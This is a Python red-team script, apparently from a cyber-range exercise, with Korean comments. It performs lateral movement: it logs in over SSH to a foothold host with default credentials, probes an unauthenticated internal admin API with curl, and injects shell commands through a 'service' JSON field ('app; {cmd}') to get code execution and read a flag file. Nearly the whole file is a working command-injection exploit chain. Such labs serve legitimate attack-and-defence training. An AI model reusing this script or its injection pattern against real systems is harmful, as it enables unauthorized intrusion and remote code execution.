"""Path L2 — 내부 무인증 API 측면이동 (T1021 + T1190).

ubuntu-arena에서 backend-net의 arena-internal:8080 무인증 관리 API를 호출,
명령 주입으로 셸을 획득한다.
선행 조건: A/B/C 중 하나로 ubuntu-arena 셸 확보.
"""

from __future__ import annotations

import os

import paramiko

from lib.event_bus import publish

PIVOT_HOST = os.environ.get("TARGET_HOST", "10.66.10.20")
API_HOST = os.environ.get("LATERAL_HOST", "10.66.20.30")
API_PORT = 8080
USER = os.environ.get("FOOTHOLD_USER", "deploy")
PASSWORD = os.environ.get("FOOTHOLD_PASS", "password123")


def get_shell() -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(PIVOT_HOST, port=22, username=USER, password=PASSWORD, timeout=5)
        return client
    except Exception as e:
        print(f"[red] SSH 접속 실패: {e}")
        return None


def probe_api(client: paramiko.SSHClient) -> bool:
    _, stdout, _ = client.exec_command(
        f"curl -s -o /dev/null -w '%{{http_code}}' http://{API_HOST}:{API_PORT}/health",
        timeout=10,
    )
    code = stdout.read().decode().strip()
    return code == \"200\"


def call_admin_api(client: paramiko.SSHClient, endpoint: str, data: str = "") -> str:
    if data:
        cmd = f"curl -s -X POST http://{API_HOST}:{API_PORT}{endpoint} -H 'Content-Type: application/json' -d '{data}'"
    else:
        cmd = f"curl -s http://{API_HOST}:{API_PORT}{endpoint}"
    _, stdout, _ = client.exec_command(cmd, timeout=10)
    return stdout.read().decode()


def inject_command(client: paramiko.SSHClient, cmd: str) -> str:
    import json
    payload = json.dumps({"service": f"app; {cmd}"})
    return call_admin_api(client, "/admin/restart", payload)


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "L2", "path": "lateral"})
    print("[red] Path L2 — 내부 무인증 API 측면이동")

    client = get_shell()
    if not client:
        publish("red.done", {"summary": "셸 접속 실패"})
        raise SystemExit(0)

    if not probe_api(client):
        print("[red] API 미응답")
        publish("red.stage.result", {"stage": "api_probe", "ok": False})
        client.close()
        publish("red.done", {"summary": "API 미응답"})
        raise SystemExit(0)

    print("[red] API 접근 가능 — 명령 주입 시도")
    output = inject_command(client, "id")
    if "uid=" in output:
        print(f"[red] RCE 확인: {output.strip()}")
        publish("red.foothold", {
            "host": "arena-internal", "user": "app", "uid": 1001, "path": "L2",
        })

        flag_output = inject_command(client, "cat /opt/app/flag.txt 2>/dev/null")
        if flag_output.strip():
            print(f"[red] flag: {flag_output.strip()}")
            publish("red.objective", {"flag": flag_output.strip()})
    else:
        print("[red] 명령 주입 실패")
        publish("red.stage.result", {"stage": "api_inject", "ok": False})

    client.close()
    publish("red.done", {"summary": "무인증 API 측면이동 완료"})
